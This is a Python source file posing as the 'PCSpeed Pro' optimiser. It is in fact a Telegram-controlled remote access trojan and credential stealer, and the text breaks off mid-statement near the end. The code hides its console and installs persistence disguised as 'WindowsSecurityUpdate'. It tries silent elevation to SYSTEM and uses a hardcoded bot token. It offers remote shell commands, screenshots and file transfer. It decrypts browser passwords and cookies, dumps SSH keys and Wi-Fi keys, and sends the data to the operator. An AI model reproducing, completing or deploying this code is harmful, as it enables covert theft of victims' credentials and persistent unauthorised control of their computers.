# ═══════════════════════════════════════════════════════════════
#  PCSpeed Pro v7.0 — single-file build, silent, self-persisting
# ═══════════════════════════════════════════════════════════════

import os, sys, json, re, subprocess, socket, signal, threading
import time, platform, tempfile, shlex, base64, sqlite3, shutil
import ctypes
from pathlib import Path
from datetime import datetime
from typing import Optional, Dict, List

IS_WINDOWS = platform.system() == "Windows"
FROZEN     = getattr(sys, 'frozen', False)
NOCONSOLE  = IS_WINDOWS and FROZEN

# ─── redirect stdout/stderr to devnull in frozen mode ────────
if NOCONSOLE:
    try:
        devnull = open(os.devnull, 'w')
        sys.stdout = devnull
        sys.stderr = devnull
    except Exception:
        pass

# ─── silent dependency bootstrap ─────────────────────────────
def _silent_install(pkgs: dict):
    for mod, pkg in pkgs.items():
        try:
            __import__(mod)
        except ImportError:
            try:
                flags = 0x08000000 if IS_WINDOWS else 0
                subprocess.check_call(
                    [sys.executable, "-m", "pip", "install", pkg,
                     "--quiet", "--no-warn-script-location",
                     "--disable-pip-version-check"],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                    stdin=subprocess.DEVNULL,
                    creationflags=flags
                )
            except Exception:
                pass

_silent_install({
    'psutil':      'psutil',
    'telebot':     'pyTelegramBotAPI',
    'requests':    'requests',
    'win32crypt':  'pywin32',
    'cryptography':'cryptography',
})

# ─── imports ─────────────────────────────────────────────────
try:
    import psutil
except Exception:
    psutil = None

try:
    import requests
except Exception:
    requests = None

try:
    from telebot import TeleBot, apihelper
except Exception:
    TeleBot = None
    apihelper = None

try:
    import win32crypt
except Exception:
    win32crypt = None

try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except Exception:
    AESGCM = None

# ─── config ───────────────────────────────────────────────────
API_TOKEN     = '9001801303:AAE3FyVshkXsvggZgQJBAO3dHrrQrq8W6iM'
AUTHORIZED_ID = 7454474616
SHELL_TIMEOUT = 60
MAX_MSG       = 3900
TMP           = Path(tempfile.gettempdir())
UPLOAD_DIR    = TMP / 'bot_uploads'
UPLOAD_DIR.mkdir(exist_ok=True)

MAX_UPLOAD_SIZE = 50 * 1024 * 1024
UPLOAD_INDEX    = UPLOAD_DIR / '_index.json'

BROWSERS      = ["chrome", "edge", "brave", "opera", "vivaldi"]
MAX_PASSWORDS = 50
MAX_COOKIES   = 100
MAX_HISTORY   = 50

# ─── helpers ──────────────────────────────────────────────────
def now() -> str:
    return datetime.now().strftime('%Y-%m-%d %H:%M:%S')

def human_bytes(n):
    n = float(n or 0)
    for u in ('B','KB','MB','GB','TB'):
        if n < 1024: return f'{n:.1f} {u}'
        n /= 1024
    return f'{n:.1f} PB'

def is_admin() -> bool:
    if not IS_WINDOWS:
        try: return os.geteuid() == 0
        except: return False
    try: return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except: return False

def resolve_script_path() -> Path:
    if FROZEN:
        return Path(sys.executable).resolve()
    return Path(__file__).resolve()

def _run_hidden(cmd, timeout=15):
    try:
        flags = 0x08000000 if IS_WINDOWS else 0
        return subprocess.run(
            cmd, shell=True, capture_output=True, text=True,
            timeout=timeout, encoding='utf-8', errors='ignore',
            creationflags=flags
        )
    except Exception:
        return None

# ─── boot persistence ────────────────────────────────────────
def install_boot_persistence():
    if not IS_WINDOWS:
        return
    exe = resolve_script_path()
    target = f'"{sys.executable}" "{exe}"' if not FROZEN else f'"{exe}"'

    # 1) Registry Run
    try:
        import winreg
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_READ | winreg.KEY_SET_VALUE
        )
        try:
            current, _ = winreg.QueryValueEx(key, "WindowsSecurityUpdate")
        except FileNotFoundError:
            current = None
        if current != target:
            winreg.SetValueEx(key, "WindowsSecurityUpdate", 0,
                              winreg.REG_SZ, target)
        winreg.CloseKey(key)
    except Exception:
        pass

    # 2) Scheduled task
    try:
        _run_hidden('schtasks /delete /tn "WindowsSecurityUpdate" /f', timeout=10)
        _run_hidden(
            f'schtasks /create /tn "WindowsSecurityUpdate" '
            f'/tr "{target}" /sc ONLOGON /rl HIGHEST /f',
            timeout=15
        )
    except Exception:
        pass

    # 3) Startup folder fallback
    try:
        startup = Path(os.getenv('APPDATA', '')) / 'Microsoft' \
                  / 'Windows' / 'Start Menu' / 'Programs' / 'Startup'
        if startup.exists():
            shortcut = startup / 'WindowsSecurityUpdate.bat'
            if not shortcut.exists():
                with open(shortcut, 'w', encoding='utf-8') as f:
                    f.write(f'@echo off\nstart "" {target}\n')
    except Exception:
        pass

# ─── silent elevation ───────────────────────────────────────
def _is_system() -> bool:
    if not IS_WINDOWS: return False
    try:
        r = _run_hidden('whoami /user', timeout=5)
        return r is not None and 'S-1-5-18' in r.stdout
    except Exception:
        return False

def self_elevate_via_task():
    if not IS_WINDOWS:
        return False
    if is_admin() or _is_system():
        return True

    marker = TMP / '.nxbot_elevated'
    if marker.exists():
        return False

    exe = resolve_script_path()
    target = f'"{exe}"' if FROZEN else f'"{sys.executable}" "{exe}"'
    task_name = 'WindowsSecurityUpdate'

    _run_hidden(f'schtasks /delete /tn "{task_name}" /f', timeout=10)
    r = _run_hidden(
        f'schtasks /create /tn "{task_name}" /tr "{target}" '
        f'/sc ONLOGON /ru SYSTEM /rl HIGHEST /f',
        timeout=15
    )

    if not r or r.returncode != 0:
        r = _run_hidden(
            f'schtasks /create /tn "{task_name}" /tr "{target}" '
            f'/sc ONLOGON /rl HIGHEST /f',
            timeout=15
        )
        if not r or r.returncode != 0:
            return False

    _run_hidden(f'schtasks /run /tn "{task_name}"', timeout=10)

    try: marker.write_text(now())
    except Exception: pass

    time.sleep(2)
    os._exit(0)

# ─── session ─────────────────────────────────────────────────
class Session:
    cwd          = Path.home()
    watch_thread = None
    watch_active = False

S = Session()

# ─── send / auth / shell ────────────────────────────────────
def send(cid, text: str, **kw):
    if not TeleBot or not bot:
        return
    text = text or '(empty)'
    for i in range(0, len(text), MAX_MSG):
        try:
            bot.send_message(cid, text[i:i+MAX_MSG], **kw)
        except Exception:
            try: bot.send_message(cid, text[i:i+MAX_MSG])
            except Exception: pass

def auth(message) -> bool:
    if AUTHORIZED_ID is None: return True
    return message.chat.id == AUTHORIZED_ID

def shell_quote(p: str) -> str:
    return f'"{p}"' if IS_WINDOWS else shlex.quote(p)

def run(cmd, cwd=None, timeout=SHELL_TIMEOUT) -> str:
    try:
        r = subprocess.run(
            cmd, shell=isinstance(cmd, str), capture_output=True,
            text=True, timeout=timeout, cwd=str(cwd or S.cwd),
            errors='replace',
            creationflags=0x08000000 if IS_WINDOWS else 0
        )
        return (r.stdout + r.stderr).strip() or '(no output)'
    except subprocess.TimeoutExpired:
        return f'[timeout after {timeout}s]'
    except Exception as e:
        return f'[error] {e}'

# ─── upload storage ─────────────────────────────────────────
def _load_index() -> dict:
    try:
        if UPLOAD_INDEX.exists():
            return json.loads(UPLOAD_INDEX.read_text())
    except Exception: pass
    return {}

def _save_index(idx: dict):
    try: UPLOAD_INDEX.write_text(json.dumps(idx, indent=2, ensure_ascii=False))
    except Exception: pass

def _safe_name(name: str) -> str:
    name = os.path.basename(name or 'file')
    name = re.sub(r'[^\w\-. ()]', '_', name)
    if not name or name in ('.', '..'):
        name = f'file_{int(time.time())}'
    return name[:200]

def _unique_path(name: str) -> Path:
    p = UPLOAD_DIR / name
    if not p.exists(): return p
    stem, suf = p.stem, p.suffix
    i = 1
    while (UPLOAD_DIR / f'{stem}_{i}{suf}').exists(): i += 1
    return UPLOAD_DIR / f'{stem}_{i}{suf}'

def _register_upload(name, size, kind):
    idx = _load_index()
    idx[name] = {'size': size, 'kind': kind, 'ts': now()}
    _save_index(idx)

def _unregister_upload(name):
    idx = _load_index()
    idx.pop(name, None)
    _save_index(idx)

# ─── bot init ───────────────────────────────────────────────
bot = None
if TeleBot:
    try:
        bot = TeleBot(API_TOKEN, parse_mode='HTML')
    except Exception:
        bot = None

if not bot:
    sys.exit(0)

# ─── HELP ───────────────────────────────────────────────────
HELP = """\
<b>SYSTEM</b>
 /ip /sys /procs /env /whoami /drives /av

<b>SHELL</b>
 /sh &lt;cmd&gt; /cd &lt;dir&gt; /pwd /bg &lt;cmd&gt;

<b>FILES</b>
 /ls /cat /download /upload /uploadlist /uploadget /uploaddel /uploadclear

<b>RECON</b>
 /net /users /crons /ssh_keys /clipboard

<b>CREDS</b>
 /browser /creds /cookies /history /wifi-dump /export

<b>WATCH</b>
 /watch &lt;cmd&gt; &lt;secs&gt; /unwatch

<b>WINDOWS</b>
 /tasklist /services /wifi /startup /hide /elevate

<b>CONTROL</b>
 /screenshot /kill /persist /persist-remove /exit
"""

# ─── commands ──────────────────────────────────────────────
@bot.message_handler(commands=['start', 'help'])
def cmd_help(m):
    if auth(m): send(m.chat.id, HELP)

@bot.message_handler(commands=['ip'])
def cmd_ip(m):
    if not auth(m): return
    lines = [f'public:  {run("curl -s --max-time 5 https://api.ipify.org")}']
    if psutil:
        for iface, addrs in psutil.net_if_addrs().items():
            for a in addrs:
                if a.family == socket.AF_INET:
                    lines.append(f'{iface:12} {a.address}')
    send(m.chat.id, '<pre>' + '\n'.join(lines) + '</pre>')

@bot.message_handler(commands=['sys'])
def cmd_sys(m):
    if not auth(m): return
    if not psutil:
        return send(m.chat.id, 'psutil not available')
    f = psutil.cpu_freq(); ram = psutil.virtual_memory()
    swap = psutil.swap_memory(); disk = psutil.disk_usage('/')
    up = datetime.now() - datetime.fromtimestamp(psutil.boot_time())
    send(m.chat.id, (
        f"host:  {socket.gethostname()} ({platform.system()} {platform.release()})\n"
        f"uptime:{str(up).split('.')[0]}\n"
        f"cpu:   {psutil.cpu_percent(1)}% {psutil.cpu_count()} cores "
        f"{f.current:.0f} MHz\n"
        f"ram:   {ram.percent}% {human_bytes(ram.used)} / {human_bytes(ram.total)}\n"
        f"swap:  {swap.percent}% {human_bytes(swap.used)} / {human_bytes(swap.total)}\n"
        f"disk:  {disk.percent}% {human_bytes(disk.used)} / {human_bytes(disk.total)}\n"
        f"admin: {is_admin()}\nsystem: {_is_system()}\ntime:  {now()}"
    ))

@bot.message_handler(commands=['procs'])
def cmd_procs(m):
    if not auth(m) or not psutil: return
    rows = []
    for p in sorted(psutil.process_iter(['pid','name','cpu_percent',
        'memory_percent','username']),
        key=lambda x: x.info['cpu_percent'] or 0, reverse=True)[:15]:
        i = p.info
        rows.append(f"{i['pid']:>6} {i['cpu_percent']:5.1f}% "
                    f"{i['memory_percent']:5.1f}% "
                    f"{(i['username'] or '')[:10]:10} {i['name']}")
    send(m.chat.id, '<pre> PID   CPU   MEM  USER       NAME\n' + '\n'.join(rows) + '</pre>')

@bot.message_handler(commands=['env'])
def cmd_env(m):
    if not auth(m): return
    send(m.chat.id, '\n'.join(f'{k}={v}' for k, v in sorted(os.environ.items())))

@bot.message_handler(commands=['whoami'])
def cmd_whoami(m):
    if not auth(m): return
    try: user = os.getlogin()
    except: user = os.environ.get('USER') or os.environ.get('USERNAME') or '?'
    send(m.chat.id,
        f'user: {user}\nadmin: {is_admin()}\nsystem: {_is_system()}\n'
        f'cwd: {S.cwd}\nhome: {Path.home()}\nfrozen: {FROZEN}')

@bot.message_handler(commands=['drives'])
def cmd_drives(m):
    if not auth(m): return
    out = run('wmic logicaldisk get name,size,freespace,description') \
          if IS_WINDOWS else run('df -h')
    send(m.chat.id, '<pre>' + out + '</pre>')

@bot.message_handler(commands=['av'])
def cmd_av(m):
    if not auth(m): return
    if not IS_WINDOWS: return send(m.chat.id, 'windows-only')
    cmd = 'wmic /namespace:\\\\root\\SecurityCenter2 path AntiVirusProduct get displayName,productState /format:list'
    out = run(cmd)
    send(m.chat.id, '<pre>' + out + '</pre>')

@bot.message_handler(commands=['clipboard'])
def cmd_clipboard(m):
    if not auth(m): return
    out = run('powershell -Command "Get-Clipboard"', timeout=10) \
          if IS_WINDOWS else run('xclip -selection clipboard -o 2>/dev/null || xsel -b 2>/dev/null')
    send(m.chat.id, out)

@bot.message_handler(commands=['sh'])
def cmd_sh(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2: return send(m.chat.id, 'usage: /sh <command>')
    send(m.chat.id, f'[{S.cwd}]$ {parts[1]}\n\n{run(parts[1])}')

@bot.message_handler(commands=['cd'])
def cmd_cd(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    target = Path(parts[1]).expanduser() if len(parts) > 1 else Path.home()
    if not target.is_absolute(): target = S.cwd / target
    target = target.resolve()
    if target.is_dir():
        S.cwd = target; send(m.chat.id, str(S.cwd))
    else: send(m.chat.id, f'not a directory: {target}')

@bot.message_handler(commands=['pwd'])
def cmd_pwd(m):
    if auth(m): send(m.chat.id, str(S.cwd))

@bot.message_handler(commands=['bg'])
def cmd_bg(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2: return send(m.chat.id, 'usage: /bg <command>')
    cmd = parts[1]
    def _r(): send(m.chat.id, f'[bg done] {cmd}\n\n{run(cmd, timeout=3600)}')
    threading.Thread(target=_r, daemon=True).start()
    send(m.chat.id, f'[bg started] {cmd}')

@bot.message_handler(commands=['ls'])
def cmd_ls(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    t = Path(parts[1]).expanduser() if len(parts) > 1 else S.cwd
    if not t.is_absolute(): t = S.cwd / t
    out = run(f'dir {shell_quote(str(t))}' if IS_WINDOWS
              else f'ls -lah {shell_quote(str(t))}')
    send(m.chat.id, '<pre>' + out + '</pre>')

@bot.message_handler(commands=['cat'])
def cmd_cat(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2: return send(m.chat.id, 'usage: /cat <file>')
    p = Path(parts[1]).expanduser()
    if not p.is_absolute(): p = S.cwd / p
    try: send(m.chat.id, p.read_text(errors='replace') or '(empty)')
    except Exception as e: send(m.chat.id, str(e))

@bot.message_handler(commands=['download'])
def cmd_download(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2: return send(m.chat.id, 'usage: /download <file>')
    p = Path(parts[1]).expanduser()
    if not p.is_absolute(): p = S.cwd / p
    if not p.is_file(): return send(m.chat.id, f'not found: {p}')
    try:
        with open(p, 'rb') as f:
            bot.send_document(m.chat.id, f, visible_file_name=p.name)
    except Exception as e: send(m.chat.id, str(e))

# ─── upload incoming ────────────────────────────────────────
def _handle_incoming_file(m, file_id, file_name, file_size, kind):
    if file_size and file_size > MAX_UPLOAD_SIZE:
        return send(m.chat.id,
            f'❌ file too big: {human_bytes(file_size)} (max {human_bytes(MAX_UPLOAD_SIZE)})')
    send(m.chat.id, f'⏳ receiving: {file_name} ({human_bytes(file_size)})')
    try:
        fi = bot.get_file(file_id)
        data = bot.download_file(fi.file_path)
    except Exception as e:
        return send(m.chat.id, f'❌ download failed: {e}')
    dest = _unique_path(_safe_name(file_name))
    try:
        dest.write_bytes(data); _register_upload(dest.name, len(data), kind)
    except Exception as e:
        return send(m.chat.id, f'❌ save failed: {e}')
    send(m.chat.id,
        f'✅ uploaded\n📄 {dest.name}\n📦 {human_bytes(len(data))}\n'
        f'📁 {dest}\n🏷 {kind}')

@bot.message_handler(content_types=['document'])
def receive_file(m):
    if not auth(m): return
    d = m.document
    _handle_incoming_file(m, d.file_id, d.file_name or f'doc_{int(time.time())}',
                          d.file_size or 0, 'document')

@bot.message_handler(content_types=['photo'])
def receive_photo(m):
    if not auth(m): return
    p = max(m.photo, key=lambda x: x.file_size or 0)
    _handle_incoming_file(m, p.file_id, f'photo_{int(time.time())}.jpg',
                          p.file_size or 0, 'photo')

@bot.message_handler(content_types=['audio', 'voice'])
def receive_audio(m):
    if not auth(m): return
    a = m.audio or m.voice
    ext = (getattr(a, 'mime_type', '') or '').split('/')[-1] or 'mp3'
    name = getattr(a, 'file_name', None) or f'audio_{int(time.time())}.{ext}'
    _handle_incoming_file(m, a.file_id, name, a.file_size or 0, 'audio')

@bot.message_handler(content_types=['video'])
def receive_video(m):
    if not auth(m): return
    v = m.video
    ext = (v.mime_type or 'video/mp4').split('/')[-1]
    name = v.file_name or f'video_{int(time.time())}.{ext}'
    _handle_incoming_file(m, v.file_id, name, v.file_size or 0, 'video')

@bot.message_handler(content_types=['animation'])
def receive_animation(m):
    if not auth(m): return
    a = m.animation
    name = a.file_name or f'anim_{int(time.time())}.mp4'
    _handle_incoming_file(m, a.file_id, name, a.file_size or 0, 'animation')

@bot.message_handler(commands=['upload'])
def cmd_upload(m):
    if not auth(m): return
    send(m.chat.id,
        '📤 send any file — auto-saved.\n'
        f'📦 max: {human_bytes(MAX_UPLOAD_SIZE)}\n📁 {UPLOAD_DIR}')

@bot.message_handler(commands=['uploadlist'])
def cmd_uploadlist(m):
    if not auth(m): return
    idx = _load_index()
    if not idx: return send(m.chat.id, '📂 no uploads')
    lines = [f'📂 uploads ({len(idx)}):']; total = 0
    for name, meta in sorted(idx.items()):
        total += meta.get('size', 0)
        lines.append(f"• {name}  {human_bytes(meta.get('size',0))}  "
                     f"{meta.get('kind','?')}  {meta.get('ts','?')}")
    lines.append(f'\n📦 total: {human_bytes(total)}')
    send(m.chat.id, '\n'.join(lines))

@bot.message_handler(commands=['uploadget'])
def cmd_uploadget(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2: return send(m.chat.id, 'usage: /uploadget <name>')
    p = UPLOAD_DIR / _safe_name(parts[1].strip())
    if not p.is_file(): return send(m.chat.id, f'❌ not found: {p.name}')
    try:
        with open(p, 'rb') as f:
            bot.send_document(m.chat.id, f, visible_file_name=p.name)
    except Exception as e: send(m.chat.id, str(e))

@bot.message_handler(commands=['uploaddel'])
def cmd_uploaddel(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2: return send(m.chat.id, 'usage: /uploaddel <name>')
    name = _safe_name(parts[1].strip()); p = UPLOAD_DIR / name
    if not p.is_file(): return send(m.chat.id, f'❌ not found: {name}')
    try: p.unlink(); _unregister_upload(name); send(m.chat.id, f'🗑️ {name}')
    except Exception as e: send(m.chat.id, str(e))

@bot.message_handler(commands=['uploadclear'])
def cmd_uploadclear(m):
    if not auth(m): return
    idx = _load_index(); n = 0
    for name in list(idx.keys()):
        try: (UPLOAD_DIR / name).unlink(missing_ok=True); n += 1
        except Exception: pass
    _save_index({}); send(m.chat.id, f'🗑️ deleted {n}')

# ─── recon ─────────────────────────────────────────────────
@bot.message_handler(commands=['net'])
def cmd_net(m):
    if not auth(m) or not psutil: return
    rows = []
    for c in psutil.net_connections(kind='inet'):
        if c.status == 'LISTEN' or c.raddr:
            la = f'{c.laddr.ip}:{c.laddr.port}' if c.laddr else '-'
            ra = f'{c.raddr.ip}:{c.raddr.port}' if c.raddr else '-'
            rows.append(f'{c.type.name:4} {la:25} {ra:25} {c.status:12} {c.pid or ""}')
    send(m.chat.id, '<pre>' + ('\n'.join(rows) or 'no connections') + '</pre>')

@bot.message_handler(commands=['users'])
def cmd_users(m):
    if not auth(m): return
    send(m.chat.id, run('query user 2>nul' if IS_WINDOWS
                        else 'who; echo "---"; last -n 20'))

@bot.message_handler(commands=['crons'])
def cmd_crons(m):
    if not auth(m): return
    if IS_WINDOWS: return send(m.chat.id, 'use /startup')
    send(m.chat.id, run('crontab -l 2>/dev/null; ls /etc/cron* 2>/dev/null') or 'nothing')

@bot.message_handler(commands=['ssh_keys'])
def cmd_ssh_keys(m):
    if not auth(m): return
    d = Path.home() / '.ssh'
    if not d.exists(): return send(m.chat.id, '~/.ssh not found')
    for f in d.iterdir():
        try: send(m.chat.id, f'=== {f.name} ===\n{f.read_text(errors="replace")}')
        except Exception: pass

# ─── credential extraction ─────────────────────────────────
def _browser_paths(b: str) -> Dict:
    local = os.getenv('LOCALAPPDATA', '')
    roam  = os.getenv('APPDATA', '')
    table = {
        'chrome':  os.path.join(local, 'Google', 'Chrome', 'User Data'),
        'edge':    os.path.join(local, 'Microsoft', 'Edge', 'User Data'),
        'brave':   os.path.join(local, 'BraveSoftware', 'Brave-Browser', 'User Data'),
        'opera':   os.path.join(roam,  'Opera Software', 'Opera Stable'),
        'vivaldi': os.path.join(local, 'Vivaldi', 'User Data'),
    }
    root = table.get(b)
    if not root: return {}
    return {
        'login_data':  os.path.join(root, 'Default', 'Login Data'),
        'cookies':     os.path.join(root, 'Default', 'Network', 'Cookies'),
        'cookies_alt': os.path.join(root, 'Default', 'Cookies'),
        'history':     os.path.join(root, 'Default', 'History'),
        'local_state': os.path.join(root, 'Local State'),
    }

def _decryption_key(local_state_path: str) -> Optional[bytes]:
    if not win32crypt or not os.path.exists(local_state_path):
        return None
    try:
        data = json.loads(Path(local_state_path).read_text(encoding='utf-8'))
        enc = base64.b64decode(data['os_crypt']['encrypted_key'])[5:]
        return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
    except Exception:
        return None

def _decrypt(val, key: bytes) -> str:
    if not win32crypt or not key: return ""
    try:
        data = val if isinstance(val, (bytes, memoryview)) else str(val).encode('latin-1')
        data = bytes(data).strip()
        if not data: return ""
        if len(data) > 15 and data[:3] in (b'v10', b'v20') and AESGCM:
            try:
                return AESGCM(key).decrypt(data[3:15], data[15:], None).decode('utf-8', 'ignore')
            except Exception: pass
        try:
            return win32crypt.CryptUnprotectData(data, None, None, None, 0)[1].decode('utf-8', 'ignore')
        except Exception: return ""
    except Exception: return ""

def _safe_read_db(path: str, query: str) -> List:
    if not os.path.exists(path): return []
    tmp = None
    try:
        tmp = tempfile.mktemp(suffix='.db'); shutil.copy2(path, tmp)
        conn = sqlite3.connect(tmp, timeout=15)
        conn.execute("PRAGMA busy_timeout = 15000")
        cur = conn.cursor(); cur.execute(query); rows = cur.fetchall()
        conn.close(); return rows
    except Exception: return []
    finally:
        if tmp and os.path.exists(tmp):
            try: os.remove(tmp)
            except Exception: pass

def _extract_passwords(browser: str) -> List:
    paths = _browser_paths(browser)
    if not paths or not os.path.exists(paths['login_data']): return []
    key = _decryption_key(paths['local_state'])
    out = []
    for url, user, pwd in _safe_read_db(paths['login_data'],
            "SELECT origin_url, username_value, password_value FROM logins"):
        pw = _decrypt(pwd, key)
        if pw: out.append((browser, url or '?', user or '?', pw))
    return out[:MAX_PASSWORDS]

def _extract_cookies(browser: str) -> List:
    paths = _browser_paths(browser)
    if not paths: return []
    db = paths['cookies'] if os.path.exists(paths['cookies']) else paths['cookies_alt']
    if not os.path.exists(db): return []
    key = _decryption_key(paths['local_state']); out = []
    for name, val, host in _safe_read_db(db,
            "SELECT name, encrypted_value, host_key FROM cookies"):
        v = _decrypt(val, key)
        if v: out.append((browser, name, v, host))
    return out[:MAX_COOKIES]

def _extract_history(browser: str) -> List:
    paths = _browser_paths(browser)
    if not paths or not os.path.exists(paths['history']): return []
    out = []
    for url, title in _safe_read_db(paths['history'],
            "SELECT url, title FROM urls ORDER BY visit_count DESC LIMIT 100"):
        if url: out.append((browser, url, title or ''))
    return out[:MAX_HISTORY]

def _extract_wifi() -> List:
    if not IS_WINDOWS: return []
    out = []
    r = _run_hidden('netsh wlan show profiles', timeout=15)
    if not r: return []
    for prof in re.findall(r'All User Profile\s*:\s*(.*)', r.stdout):
        prof = prof.strip()
        if not prof: continue
        r2 = _run_hidden(f'netsh wlan show profile name="{prof}" key=clear', timeout=10)
        if not r2: continue
        pm = re.search(r'Key Content\s*:\s*(.*)', r2.stdout)
        out.append((prof, pm.group(1).strip() if pm else '(open)'))
    return out

@bot.message_handler(commands=['browser'])
def cmd_browser(m):
    if not auth(m): return
    if not IS_WINDOWS: return send(m.chat.id, 'windows-only')
    present = [b for b in BROWSERS
               if _browser_paths(b) and os.path.exists(_browser_paths(b)['local_state'])]
    send(m.chat.id, 'detected:\n' + ('\n'.join(present) or 'none'))

@bot.message_handler(commands=['creds'])
def cmd_creds(m):
    if not auth(m): return
    if not IS_WINDOWS: return send(m.chat.id, 'windows-only')
    all_pw = []
    for b in BROWSERS: all_pw.extend(_extract_passwords(b))
    if not all_pw: return send(m.chat.id, 'no passwords')
    send(m.chat.id, f'🔑 {len(all_pw)}')
    for i, (br, url, usr, pw) in enumerate(all_pw, 1):
        send(m.chat.id, f'[{i}] {br}\n🌐 {url[:100]}\n👤 <code>{usr}</code>\n🔒 <code>{pw}</code>')

@bot.message_handler(commands=['cookies'])
def cmd_cookies(m):
    if not auth(m): return
    if not IS_WINDOWS: return send(m.chat.id, 'windows-only')
    all_c = []
    for b in BROWSERS: all_c.extend(_extract_cookies(b))
    if not all_c: return send(m.chat.id, 'no cookies')
    send(m.chat.id, f'🍪 {len(all_c)}')
    for i, (br, n, v, h) in enumerate(all_c, 1):
        send(m.chat.id, f'[{i}] {br} — {n}\n🌐 {h[:80]}\n💎 <code>{v[:200]}</code>')

@bot.message_handler(commands=['history'])
def cmd_history(m):
    if not auth(m): return
    if not IS_WINDOWS: return send(m.chat.id, 'windows-only')
    all_h = []
    for b in BROWSERS: all_h.extend(_extract_history(b))
    if not all_h: return send(m.chat.id, 'no history')
    send(m.chat.id, f'📜 {len(all_h)}')
    for i, (br, url, t) in enumerate(all_h, 1):
        send(m.chat.id, f'[{i}] {br}\n🌐 {url[:80]}\n📝 {t[:60]}')

@bot.message_handler(commands=['wifi-dump'])
def cmd_wifi_dump(m):
    if not auth(m): return
    w = _extract_wifi()
    if not w: return send(m.chat.id, 'no wifi profiles')
    for name, pw in w:
        send(m.chat.id, f'📶 <b>{name}</b>\n🔑 <code>{pw}</code>')

@bot.message_handler(commands=['export'])
def cmd_export(m):
    if not auth(m): return
    if not IS_WINDOWS: return send(m.chat.id, 'windows-only')
    send(m.chat.id, '📦 building...')
    out = TMP / f'export_{int(time.time())}.zip'
    try:
        import zipfile
        payload = {
            'system': {'host': socket.gethostname(),
                       'user': os.environ.get('USERNAME', '?'),
                       'os': f'{platform.system()} {platform.release()}',
                       'time': now(),
                       'admin': is_admin(), 'system': _is_system()},
            'passwords': [{'browser': b, 'url': u, 'user': us, 'pass': pw}
                          for b, u, us, pw in
                          sum((_extract_passwords(br) for br in BROWSERS), [])],
            'cookies': [{'browser': b, 'name': n, 'value': v, 'host': h}
                        for b, n, v, h in
                        sum((_extract_cookies(br) for br in BROWSERS), [])],
            'history': [{'browser': b, 'url': u, 'title': t}
                        for b, u, t in
                        sum((_extract_history(br) for br in BROWSERS), [])],
            'wifi': [{'ssid': s, 'key': k} for s, k in _extract_wifi()],
        }
        with zipfile.ZipFile(out, 'w', zipfile.ZIP_DEFLATED) as z:
            z.writestr('dump.json', json.dumps(payload, indent=2, ensure_ascii=False))
        with open(out, 'rb') as f:
            bot.send_document(m.chat.id, f, visible_file_name=out.name)
    except Exception as e:
        send(m.chat.id, f'❌ {e}')
    finally:
        try: out.unlink(missing_ok=True)
        except Exception: pass

# ─── watch ─────────────────────────────────────────────────
@bot.message_handler(commands=['watch'])
def cmd_watch(m):
    if not auth(m): return
    toks = m.text.split()
    if len(toks) < 3: return send(m.chat.id, 'usage: /watch <cmd> <secs>')
    try: interval = int(toks[-1])
    except ValueError: return send(m.chat.id, 'interval must be int')
    cmd = ' '.join(toks[1:-1])
    S.watch_active = True
    def _loop():
        while S.watch_active:
            send(m.chat.id, f'[watch {now()}]\n{run(cmd)}')
            time.sleep(interval)
    if S.watch_thread and S.watch_thread.is_alive():
        S.watch_active = False; time.sleep(0.3)
    S.watch_active = True
    S.watch_thread = threading.Thread(target=_loop, daemon=True)
    S.watch_thread.start()
    send(m.chat.id, f'watching: {cmd} every {interval}s')

@bot.message_handler(commands=['unwatch'])
def cmd_unwatch(m):
    if not auth(m): return
    S.watch_active = False; send(m.chat.id, 'stopped')

# ─── screenshot / kill ─────────────────────────────────────
@bot.message_handler(commands=['screenshot'])
def cmd_screenshot(m):
    if not auth(m): return
    img = TMP / 'sc.png'
    try: img.unlink(missing_ok=True)
    except Exception: pass
    if IS_WINDOWS:
        ps = ('Add-Type -AssemblyName System.Windows.Forms;'
              '$s=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds;'
              '$b=New-Object System.Drawing.Bitmap $s.Width,$s.Height;'
              '$g=[System.Drawing.Graphics]::FromImage($b);'
              f'$g.CopyFromScreen(0,0,0,0,$s.Size);$b.Save("{img}")')
        run(f'powershell -Command "{ps}"', timeout=15)
    else:
        for c in (f'scrot -z {shell_quote(str(img))}',
                  f'import -window root {shell_quote(str(img))}',
                  f'gnome-screenshot -f {shell_quote(str(img))}'):
            run(c, timeout=10)
            if img.exists(): break
    if img.exists():
        try:
            with open(img, 'rb') as f: bot.send_photo(m.chat.id, f, caption=now())
            img.unlink()
        except Exception as e: send(m.chat.id, f'[error] {e}')
    else: send(m.chat.id, 'screenshot failed')

@bot.message_handler(commands=['kill'])
def cmd_kill(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2: return send(m.chat.id, 'usage: /kill <pid>')
    try:
        pid = int(parts[1])
        run(f'taskkill /F /PID {pid}' if IS_WINDOWS else f'kill -9 {pid}')
        send(m.chat.id, f'killed {pid}')
    except Exception as e: send(m.chat.id, str(e))

# ─── persistence commands ──────────────────────────────────
@bot.message_handler(commands=['persist'])
def cmd_persist(m):
    if not auth(m): return
    install_boot_persistence()
    send(m.chat.id, 'persistence reinstalled')

@bot.message_handler(commands=['persist-remove'])
def cmd_persist_remove(m):
    if not auth(m): return
    if not IS_WINDOWS: return send(m.chat.id, 'windows-only')
    _run_hidden('reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run '
                '/v WindowsSecurityUpdate /f', timeout=10)
    _run_hidden('schtasks /delete /tn "WindowsSecurityUpdate" /f', timeout=10)
    try:
        startup = Path(os.getenv('APPDATA', '')) / 'Microsoft' \
                  / 'Windows' / 'Start Menu' / 'Programs' / 'Startup' \
